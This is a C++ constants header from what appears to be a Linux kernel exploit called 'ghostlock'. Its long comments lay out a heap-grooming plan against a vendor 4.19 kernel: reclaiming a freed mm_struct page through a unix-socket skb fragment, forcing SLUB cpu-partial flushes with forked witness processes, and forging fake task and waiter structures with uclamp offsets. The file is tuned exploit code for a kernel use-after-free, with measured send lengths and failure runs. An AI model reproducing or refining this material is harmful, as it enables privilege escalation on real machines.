#ifndef GHOSTLOCK_KERNEL_CONSTANTS_HPP
#define GHOSTLOCK_KERNEL_CONSTANTS_HPP

#include <cstdint>

#include "kernel/offset.h"

namespace ghostlock::kernel {
    inline constexpr unsigned PAGE_SHIFT = 12;
    inline constexpr unsigned long PAGE_SIZE = 1UL << PAGE_SHIFT;
    inline constexpr unsigned KS_PAGE_SIZE = 4096;
    inline constexpr unsigned long long KS_PAGE_MASK = 0xfffULL;

    inline constexpr long long SKB_DATA_DELTA = -0xe80LL;
    inline constexpr unsigned long MM_STRUCT_SZ = 0x500;

    inline constexpr unsigned MM_ORDER = 3;
    inline constexpr unsigned MM_PARTIALS = 5;

    inline constexpr unsigned long ORDER3_SIZE = PAGE_SIZE << MM_ORDER;
    inline constexpr unsigned long SKB_SEND_SIZE = ORDER3_SIZE * 2;
    /* Payload sendmsg length so unix_stream_sendmsg() yields ONE skb with a
     * linear head of 0xE80 bytes plus a single order-3 frag page that recycles
     * the freed mm_struct slab page (vendor 4.19: UNIX_SKB_FRAGS_SZ = 32768 ⇒
     * max_page_order = 3; size cap 0x8EC0). Arithmetic (see
     * data/payload-sendlen-0x8e80-plan.md): data_len =
     * PAGE_ALIGN(size − SKB_MAX_HEAD(0)=0xEC0) = 0x8000 (npages = 8 ⇒ first
     * frag order-3), linear = size − data_len = 0xE80 ⇒ the frag copy places
     * buffer[0xE80 + i] at page[i], which is exactly what SKB_DATA_DELTA
     * (−0xe80) assumes. A shorter send gives npages = 7 ⇒ the first frag is
     * order-2 at best ⇒ NO order-3 alloc ever ⇒ the craft never lands on the
     * leaked page and the PI walk spins in the wait_lock trylock/retry loop
     * reading stale mm content (the 7/7 watchdog bites of 2026-12-24,
     * including run 6 with the previous ORDER3_SIZE − 320 value). */
    inline constexpr unsigned long PAYLOAD_SEND_LEN = ORDER3_SIZE + 0xE80;
    inline constexpr unsigned SKB_RECLAIM_SENDS = 4;
    /* SLUB cpu-partial: Design H v2 (data/landing-probe-plan.md, approved by the
     * owner 2026-12-24; supersedes Design G after the re-trace
     * data/p-lifecycle-retrace-b3.md falsified the mid-sequence flush model).
     * Re-trace verdict: the leak page P is pushed FROZEN onto the cpu-partial
     * list by its first close, and a frozen page emptied by frees NEVER reaches
     * the buddy (__slab_free was_frozen path, slub.c:2873-2882). A mid-sequence
     * flush parks P unfrozen on the shared node partial list, but with the large
     * churn phase I lasts seconds and get_partial_node (slub.c:1807) rips up to
     * cpu_partial/2+1 pages off that list — re-freezing P on a foreign cpu with
     * put_cpu_partial(drain=0), which never flushes. Either way P is not in the
     * buddy when the reclaim sends run: 14/14 bites, all three churn sizes.
     * Design H: keep the churn small (phase I collapses to ~ms, no exposure
     * window) and park P unfrozen deterministically right before the leak close
     * with WITNESS witness blocks forked fresh (IV-full, invisible to pops) in
     * phase F: killing the first 2 children of each block (2nd kill covers a
     * foreign fork straddling the page boundary) yields >= 14 effective
     * drain=1 pushes, so put_cpu_partial crosses s->cpu_partial = 13 within the
     * burst. The flush parks P (inuse = 1, never empty before the leak close)
     * and every witness page (inuse = 32) on the node partial list — satisfying
     * nr_partial >= min_partial = 5 for the slab_empty synchronous discard of
     * the leak close (slub.c:2892-2922), making P the LAST order-3 block freed
     * before the reclaim sends, i.e. the buddy head the frag takes. Exposure of
     * P on the node list is bounded by the remaining witness kills (~ms), too
     * short for a foreign get_partial_node rip. The remaining witness children
     * are reaped after the reclaim sends next to the churn safety net. */
    inline constexpr unsigned CHURN_BLOCKS = 8;
    inline constexpr unsigned CHURN_EXITS_PER_CLOSE = 32;
    /* Witness blocks for the Design H pre-leak-close flush (see above): 24
     * blocks x 2 kills = 48 pushes against a post-flush counter of 0-5, giving
     * ~8 pushes of margin even if foreign forks straddle every page boundary.
     * Only the first 2 children per block are killed before the leak close; the
     * other 32 are reaped after the reclaim sends. */
    inline constexpr unsigned WITNESS_PAGES = 24;
    inline constexpr unsigned long FOPS_TABLE_OFF = FOPS_OFF;
    inline constexpr int32_t SKB_FRAG_BIAS = 0;

    inline constexpr int32_t FAKE_TASK_PRIO = 120;
    inline constexpr int32_t FAKE_WAITER_PRIO = 140;
    inline constexpr unsigned FAKE_TASK_UCLAMP_REQ_OFF = 0x350;
    inline constexpr unsigned FAKE_TASK_UCLAMP_OFF = 0x358;
    inline constexpr unsigned FAKE_UCLAMP_ACTIVE_BIT = 16;
    inline constexpr unsigned FAKE_UCLAMP_MIN_ACTIVE = 1U << FAKE_UCLAMP_ACTIVE_BIT;
    inline constexpr unsigned FAKE_UCLAMP_MAX_ACTIVE =
            (1024U | (19U << 11) | (1U << FAKE_UCLAMP_ACTIVE_BIT));

    inline constexpr unsigned TASK_COMM_LEN = 16;

    /* `select_stack_route.h` keeps a host-safe fallback macro under this name, so a
 * TU that includes it before common.h must not also declare the constexpr. */
#ifndef PSELECT_ROUTE_NFDS
    inline constexpr unsigned PSELECT_ROUTE_NFDS = 320;
#endif
    inline constexpr int32_t PSELECT_CONSUMER_NICE = 19;
    inline constexpr unsigned PSELECT_CONSUMER_SETTLE_USEC = 250000;

    struct local_sched_attr {
        uint32_t size;
        uint32_t sched_policy;
        uint64_t sched_flags;
        int32_t sched_nice;
        uint32_t sched_priority;
        uint64_t sched_runtime;
        uint64_t sched_deadline;
        uint64_t sched_period;
    };

    /* Measured direct-map end (defaults to the built-in bound). */
    extern uint64_t g_direct_map_end;
} // namespace ghostlock::kernel

#endif
